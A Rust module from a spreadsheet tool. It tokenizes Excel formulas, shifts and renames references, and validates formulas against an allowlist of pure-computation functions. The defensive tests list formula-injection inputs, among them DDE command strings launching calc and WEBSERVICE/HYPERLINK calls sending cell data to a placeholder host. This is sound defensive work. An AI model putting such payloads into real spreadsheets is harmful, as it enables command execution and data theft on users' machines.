//! Just enough of the formula grammar to move and rename references.

use super::{CellRef, MAX_COL, MAX_ROW, column_name, column_number, unwritable};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Kind {
    /// A string literal, quotes included.
    Text,
    /// A quoted sheet name, quotes included.
    Quoted,
    /// A name, function, reference or number.
    Word,
    Space,
    Punct,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) struct Token<'a> {
    pub kind: Kind,
    pub text: &'a str,
}

fn is_word(c: char) -> bool {
    c.is_alphanumeric() || matches!(c, '_' | '.' | '$' | '\\' | '?')
}

/// `None` when a quote is left open.
pub(super) fn tokens(formula: &str) -> Option<Vec<Token<'_>>> {
    let mut out = Vec::new();
    let mut rest = formula;
    while let Some(first) = rest.chars().next() {
        let (kind, len) = match first {
            '"' | '\'' => {
                // A doubled quote stands for itself.
                let mut at = 1;
                loop {
                    at += rest[at..].find(first)? + 1;
                    if rest[at..].starts_with(first) {
                        at += 1;
                    } else {
                        break;
                    }
                }
                let kind = if first == '"' {
                    Kind::Text
                } else {
                    Kind::Quoted
                };
                (kind, at)
            }
            c if is_word(c) => (Kind::Word, rest.find(|c| !is_word(c)).unwrap_or(rest.len())),
            c if c.is_whitespace() => (
                Kind::Space,
                rest.find(|c: char| !c.is_whitespace())
                    .unwrap_or(rest.len()),
            ),
            c => (Kind::Punct, c.len_utf8()),
        };
        let (text, tail) = rest.split_at(len);
        out.push(Token { kind, text });
        rest = tail;
    }
    Some(out)
}

/// The next token that is not a space.
pub(super) fn after<'a>(tokens: &[Token<'a>], at: usize) -> Option<Token<'a>> {
    tokens[at + 1..]
        .iter()
        .copied()
        .find(|t| t.kind != Kind::Space)
}

/// One side of a reference: a cell, a whole column or a whole row, with its
/// absolute markers.
#[derive(Clone, Copy)]
struct Part {
    col: Option<(bool, u32)>,
    row: Option<(bool, u32)>,
}

fn part(word: &str) -> Option<Part> {
    let (col_fixed, rest) = match word.strip_prefix('$') {
        Some(rest) => (true, rest),
        None => (false, word),
    };
    let letters = rest.bytes().take_while(u8::is_ascii_alphabetic).count();
    let (letters, rest) = rest.split_at(letters);
    let (row_fixed, digits) = match rest.strip_prefix('$') {
        Some(digits) => (true, digits),
        None => (false, rest),
    };
    let col = match letters {
        "" => None,
        _ => Some((col_fixed, column_number(letters)?)),
    };
    // Without letters the leading `$` belongs to the row.
    let row_fixed = row_fixed || (col.is_none() && col_fixed);
    let row = match digits {
        "" => None,
        _ if digits.bytes().all(|b| b.is_ascii_digit()) => Some((
            row_fixed,
            digits
                .parse()
                .ok()
                .filter(|row| (1..=MAX_ROW).contains(row))?,
        )),
        _ => return None,
    };
    (col.is_some() || row.is_some()).then_some(Part { col, row })
}

fn moved(value: (bool, u32), by: i64, max: u32) -> Option<(bool, u32)> {
    if value.0 {
        return Some(value);
    }
    let shifted = u32::try_from(i64::from(value.1) + by).ok()?;
    (1..=max).contains(&shifted).then_some((false, shifted))
}

fn shifted(part: Part, rows: i64, cols: i64) -> Option<String> {
    let mut out = String::new();
    if let Some(col) = part.col {
        let (fixed, col) = moved(col, cols, MAX_COL)?;
        if fixed {
            out.push('$');
        }
        out.push_str(&column_name(col));
    }
    if let Some(row) = part.row {
        let (fixed, row) = moved(row, rows, MAX_ROW)?;
        if fixed {
            out.push('$');
        }
        out.push_str(&row.to_string());
    }
    Some(out)
}

/// The formula as it reads when copied `rows` down and `cols` right.
pub(super) fn shift(formula: &str, rows: i64, cols: i64) -> Option<String> {
    let tokens = tokens(formula)?;
    let mut out = String::new();
    for (at, token) in tokens.iter().enumerate() {
        let next = after(&tokens, at).map(|t| t.text);
        let reference = (token.kind == Kind::Word && !matches!(next, Some("(" | "!")))
            .then(|| part(token.text))
            .flatten();
        // A lone column or row is only a reference next to a colon.
        let previous = tokens[..at]
            .iter()
            .rev()
            .find(|t| t.kind != Kind::Space)
            .map(|t| t.text);
        let in_range = next == Some(":") || previous == Some(":");
        match reference {
            Some(p) if CellRef::parse(token.text).is_some() || in_range => {
                out.push_str(&shifted(p, rows, cols).unwrap_or_else(|| "#REF!".to_owned()));
            }
            _ => out.push_str(token.text),
        }
    }
    Some(out)
}

/// Functions that only compute from the cells of this workbook. Anything else
/// is refused, so that nothing that reaches the network, another file or a
/// program can be written, including functions Excel adds later.
const FUNCTIONS: &str = "ABS ACOS ACOSH ADDRESS AGGREGATE AND ASIN ASINH ATAN ATAN2 ATANH AVEDEV \
    AVERAGE AVERAGEA AVERAGEIF AVERAGEIFS CEILING CEILING.MATH CHAR CHOOSE CLEAN CODE COLUMN \
    COLUMNS COMBIN CONCAT CONCATENATE CORREL COS COSH COUNT COUNTA COUNTBLANK COUNTIF COUNTIFS \
    DATE DATEDIF DATEVALUE DAY DAYS DAYS360 DEGREES DOLLAR EDATE EOMONTH EVEN EXACT EXP FACT \
    FALSE FIND FIXED FLOOR FLOOR.MATH FORECAST FV GCD GEOMEAN HARMEAN HLOOKUP HOUR IF IFERROR \
    IFNA IFS INDEX INT INTERCEPT IPMT IRR ISBLANK ISERR ISERROR ISEVEN ISLOGICAL ISNA ISNONTEXT \
    ISNUMBER ISODD ISOWEEKNUM ISTEXT LARGE LCM LEFT LEN LN LOG LOG10 LOOKUP LOWER MATCH MAX \
    MAXA MAXIFS MEDIAN MID MIN MINA MINIFS MINUTE MOD MODE MODE.SNGL MONTH MROUND N NA \
    NETWORKDAYS NETWORKDAYS.INTL NOT NOW NPER NPV ODD OFFSET OR PERCENTILE PERCENTILE.INC PI \
    PMT POWER PPMT PRODUCT PROPER PV QUARTILE QUARTILE.INC QUOTIENT RADIANS RAND RANDBETWEEN \
    RANK RANK.AVG RANK.EQ RATE REPLACE REPT RIGHT ROUND ROUNDDOWN ROUNDUP ROW ROWS SEARCH \
    SECOND SIGN SIN SINH SLOPE SMALL SQRT STDEV STDEV.P STDEV.S STDEVP SUBSTITUTE SUBTOTAL SUM \
    SUMIF SUMIFS SUMPRODUCT SUMSQ SWITCH T TAN TANH TEXT TEXTJOIN TIME TIMEVALUE TODAY \
    TRANSPOSE TRIM TRUE TRUNC UNICHAR UNICODE UPPER VALUE VAR VAR.P VAR.S VARP VLOOKUP WEEKDAY \
    WEEKNUM WORKDAY WORKDAY.INTL XLOOKUP XMATCH XOR YEAR YEARFRAC";
/// Newer functions that the file must spell with a `_xlfn.` prefix.
const PREFIXED: &str = "AGGREGATE CEILING.MATH CONCAT DAYS FLOOR.MATH IFNA IFS ISOWEEKNUM MAXIFS \
    MINIFS MODE.SNGL PERCENTILE.INC QUARTILE.INC RANK.AVG RANK.EQ STDEV.P STDEV.S SWITCH \
    TEXTJOIN UNICHAR UNICODE VAR.P VAR.S XLOOKUP XMATCH XOR";
const ERRORS: [&str; 7] = [
    "#NULL!", "#DIV/0!", "#VALUE!", "#REF!", "#NAME?", "#NUM!", "#N/A",
];
const MAX_FORMULA: usize = 8192;

const EXTERNAL: &str = "Formül başka bir dosyaya veya programa uzanamaz. Yalnızca bu dosyadaki \
                        hücreleri kullan.";
const SYNTAX: &str = "Formül anlaşılamadı. Parantezleri ve tırnakları kontrol et; argümanları \
                      virgülle ayır.";

/// The unquoted sheet names a qualifier token stands for.
fn qualifier_names(token: Token) -> Vec<String> {
    let text = match token.kind {
        Kind::Quoted => token.text[1..token.text.len() - 1].replace("''", "'"),
        _ => token.text.to_owned(),
    };
    text.split(':').map(str::to_owned).collect()
}

fn known(name: &str, sheets: &[String]) -> bool {
    let name = name.to_lowercase();
    sheets.iter().any(|s| s.to_lowercase() == name)
}

/// Checks a formula typed with English function names and comma separators,
/// and returns it as the file stores it.
pub(super) fn check(formula: &str, sheets: &[String]) -> Result<String, &'static str> {
    let formula = formula.strip_prefix('=').unwrap_or(formula);
    if formula.trim().is_empty() || formula.chars().count() > MAX_FORMULA {
        return Err("Formül boş ya da çok uzun.");
    }
    if formula.contains(|c: char| c.is_control() || unwritable(c)) {
        return Err(SYNTAX);
    }
    let tokens = tokens(formula).ok_or(SYNTAX)?;
    let mut meaningful = tokens.iter().filter(|t| t.kind != Kind::Space);
    let binary = |t: &Token| matches!(t.text, "*" | "/" | "^" | "&" | "=" | "<" | ">" | ",");
    // Excel reports a whole file as damaged when a stored formula is cut off.
    if meaningful
        .next()
        .is_some_and(|t| binary(t) || t.text == "%")
        || meaningful
            .next_back()
            .is_some_and(|t| binary(t) || matches!(t.text, "+" | "-" | ":" | "!"))
            // Error values such as `#REF!` end in an operator character.
            && !ERRORS.iter().any(|e| formula.trim_end().ends_with(e))
    {
        return Err(SYNTAX);
    }
    let mut out = String::new();
    let mut open = Vec::new();
    let mut at = 0;
    while at < tokens.len() {
        let token = tokens[at];
        let next = after(&tokens, at).map(|t| t.text);
        match token.kind {
            Kind::Quoted => {
                let names = qualifier_names(token);
                if next != Some("!") || !names.iter().all(|n| known(n, sheets)) {
                    return Err(EXTERNAL);
                }
            }
            Kind::Word if next == Some("!") => {
                if !known(token.text, sheets) {
                    return Err(EXTERNAL);
                }
            }
            Kind::Word if next == Some("(") => {
                let mut name = token.text.to_ascii_uppercase();
                for prefix in ["_XLFN.", "_XLWS."] {
                    name = name.trim_start_matches(prefix).to_owned();
                }
                if !FUNCTIONS.split_whitespace().any(|f| f == name) {
                    return Err(
                        "Formülde izin verilmeyen veya tanınmayan bir işlev var. İngilizce adları \
                         kullan (SUM, AVERAGE, IF gibi). İnternete, başka dosyaya veya programa \
                         ulaşan işlevler yazılamaz.",
                    );
                }
                if PREFIXED.split_whitespace().any(|f| f == name) {
                    out.push_str("_xlfn.");
                }
                out.push_str(&name);
                at += 1;
                continue;
            }
            Kind::Punct => match token.text {
                "#" => {
                    let rest: String = tokens[at..].iter().map(|t| t.text).collect();
                    let error = ERRORS.iter().find(|e| rest.starts_with(*e)).ok_or(SYNTAX)?;
                    let mut taken = 0;
                    while taken < error.len() {
                        taken += tokens[at].text.len();
                        at += 1;
                    }
                    out.push_str(error);
                    continue;
                }
                // `(SUM)(A1)` would call a function without naming it before `(`.
                "(" if out.trim_end().ends_with(')') => return Err(SYNTAX),
                "(" => open.push(")"),
                "{" => open.push("}"),
                ")" | "}" => {
                    if open.pop() != Some(token.text) {
                        return Err(SYNTAX);
                    }
                }
                ";" if open.last() == Some(&"}") => {}
                ";" => return Err("Argümanları noktalı virgülle değil virgülle ayır."),
                "|" | "[" | "]" => return Err(EXTERNAL),
                "+" | "-" | "*" | "/" | "^" | "&" | "=" | "<" | ">" | "%" | "," | ":" | "!" => {}
                _ => return Err(SYNTAX),
            },
            _ => {}
        }
        out.push_str(token.text);
        at += 1;
    }
    if open.is_empty() {
        Ok(out)
    } else {
        Err(SYNTAX)
    }
}

/// Whether a formula builds references from text, which renaming cannot follow.
pub(super) fn builds_references(formula: &str) -> bool {
    tokens(formula).is_some_and(|tokens| {
        tokens.iter().enumerate().any(|(at, t)| {
            t.text.eq_ignore_ascii_case("INDIRECT")
                && after(&tokens, at).map(|t| t.text) == Some("(")
        })
    })
}

/// The first and last sheet of every reference across several sheets.
pub(super) fn spans(formula: &str) -> Vec<(String, String)> {
    let Some(tokens) = tokens(formula) else {
        return Vec::new();
    };
    let tokens: Vec<Token> = tokens
        .into_iter()
        .filter(|t| t.kind != Kind::Space)
        .collect();
    let mut found = Vec::new();
    for (at, token) in tokens.iter().enumerate() {
        if !matches!(token.kind, Kind::Word | Kind::Quoted)
            || tokens.get(at + 1).map(|t| t.text) != Some("!")
        {
            continue;
        }
        let mut names = qualifier_names(*token);
        if names.len() == 1 && at >= 2 && tokens[at - 1].text == ":" {
            names.splice(0..0, qualifier_names(tokens[at - 2]));
        }
        if let [first, .., last] = names.as_slice() {
            found.push((first.clone(), last.clone()));
        }
    }
    found
}

/// Whether a formula uses one of `names`, such as a table, ignoring case.
pub(super) fn uses_name(formula: &str, names: &[String]) -> bool {
    tokens(formula).is_some_and(|tokens| {
        tokens.iter().any(|t| {
            t.kind == Kind::Word
                && names
                    .iter()
                    .any(|n| n.to_lowercase() == t.text.to_lowercase())
        })
    })
}

pub(super) enum Renamed {
    /// No reference to the sheet.
    Unchanged,
    Changed(String),
    /// A reference across several sheets, which cannot be rewritten.
    Spanning,
}

/// Points references to the sheet `old` at `new`. References into other
/// workbooks are left alone.
pub(super) fn rename(formula: &str, old: &str, new: &str) -> Renamed {
    let Some(tokens) = tokens(formula) else {
        return Renamed::Unchanged;
    };
    let old = old.to_lowercase();
    let mut out = String::new();
    let mut changed = false;
    let meaningful: Vec<usize> = (0..tokens.len())
        .filter(|&i| tokens[i].kind != Kind::Space)
        .collect();
    for (at, token) in tokens.iter().enumerate() {
        let qualifier = matches!(token.kind, Kind::Word | Kind::Quoted)
            && after(&tokens, at).map(|t| t.text) == Some("!");
        if qualifier {
            let position = meaningful.iter().position(|&i| i == at).unwrap_or(0);
            let before = |back: usize| {
                position
                    .checked_sub(back)
                    .map(|p| tokens[meaningful[p]].text)
            };
            let names = qualifier_names(*token);
            let external = before(1) == Some("]") || token.text.contains('[');
            let spanning = before(1) == Some(":");
            let first = if spanning { before(2) } else { None };
            let hit = names.iter().any(|n| n.to_lowercase() == old)
                || first.is_some_and(|n| n.to_lowercase() == old);
            if hit && !external {
                if spanning || names.len() > 1 {
                    return Renamed::Spanning;
                }
                out.push('\'');
                out.push_str(&new.replace('\'', "''"));
                out.push('\'');
                changed = true;
                continue;
            }
        }
        out.push_str(token.text);
    }
    if changed {
        Renamed::Changed(out)
    } else {
        Renamed::Unchanged
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn shifts_only_relative_references() {
        let moved = |f| shift(f, 1, 1).unwrap();
        assert_eq!(moved("AVERAGE(C3:D3)"), "AVERAGE(D4:E4)");
        assert_eq!(moved("$A$1+A$1+$A1"), "$A$1+B$1+$A2");
        assert_eq!(moved("SUM(A:B)+SUM(1:2)"), "SUM(B:C)+SUM(2:3)");
        assert_eq!(moved("LOG10(A1)&\"A1\""), "LOG10(B2)&\"A1\"");
        assert_eq!(moved("'A1'!B2*2"), "'A1'!C3*2");
        assert_eq!(shift("A1", -1, 0).unwrap(), "#REF!");
        assert!(tokens("\"open").is_none());
    }

    #[test]
    fn accepts_ordinary_formulas() {
        let sheets = ["9-A Notları".to_owned(), "Veri".to_owned()];
        let ok = |f| check(f, &sheets).unwrap();
        assert_eq!(ok("=average(C3:D3)"), "AVERAGE(C3:D3)");
        assert_eq!(
            ok("IF(E3>=50,\"Geçti; [x]|\",\"Kaldı\")"),
            "IF(E3>=50,\"Geçti; [x]|\",\"Kaldı\")"
        );
        assert_eq!(
            ok("'9-A Notları'!E3+Veri!$A$1"),
            "'9-A Notları'!E3+Veri!$A$1"
        );
        assert_eq!(ok("IFERROR(A1/B1,#DIV/0!)"), "IFERROR(A1/B1,#DIV/0!)");
        assert_eq!(ok("SUM({1,2;3,4})*-5%"), "SUM({1,2;3,4})*-5%");
        assert_eq!(ok("XLOOKUP (1,A:A,B:B)"), "_xlfn.XLOOKUP (1,A:A,B:B)");
    }

    #[test]
    fn refuses_reaching_outside_and_bad_syntax() {
        let sheets = ["Veri".to_owned()];
        for f in [
            "WEBSERVICE(\"http://x.invalid/\"&A1)",
            "_xlfn.WEBSERVICE(\"u\")",
            "HYPERLINK(\"http://x.invalid/\",A1)",
            "INDIRECT(\"A1\")",
            "CALL(\"a\",\"b\")",
            "RTD(\"a\",,\"b\")",
            "cmd|'/c calc'!A1",
            "DDE(\"cmd\",\"/c calc\",\"x\")",
            "[1]Veri!A1",
            "'C:\\yol\\[a.xlsx]Veri'!A1",
            "'C:\\yol\\a.xlsx'!Ad",
            "Başka!A1",
            "Table1[Puan]",
            "ORTALAMA(A1:A2)",
            "SUM(A1;A2)",
            "SUM(A1",
            "\"açık",
            "",
            "=",
            "@SUM(A1)",
            "SUM(A1)#",
            "(WEBSERVICE)(\"http://x.invalid/\")",
        ] {
            assert!(check(f, &sheets).is_err(), "{f}");
        }
    }

    #[test]
    fn renames_only_references_to_the_sheet() {
        let new = |f| match rename(f, "Veri", "Yeni Ad") {
            Renamed::Changed(text) => text,
            Renamed::Unchanged => f.to_owned(),
            Renamed::Spanning => "3d".to_owned(),
        };
        assert_eq!(new("veri!A1+'Veri'!B2"), "'Yeni Ad'!A1+'Yeni Ad'!B2");
        assert_eq!(new("\"Veri!A1\"&Veriler!A1"), "\"Veri!A1\"&Veriler!A1");
        assert_eq!(new("[1]Veri!A1"), "[1]Veri!A1");
        assert_eq!(new("SUM(Veri:Son!A1)"), "3d");
        assert_eq!(new("SUM('İlk:Veri'!A1)"), "3d");
    }
}
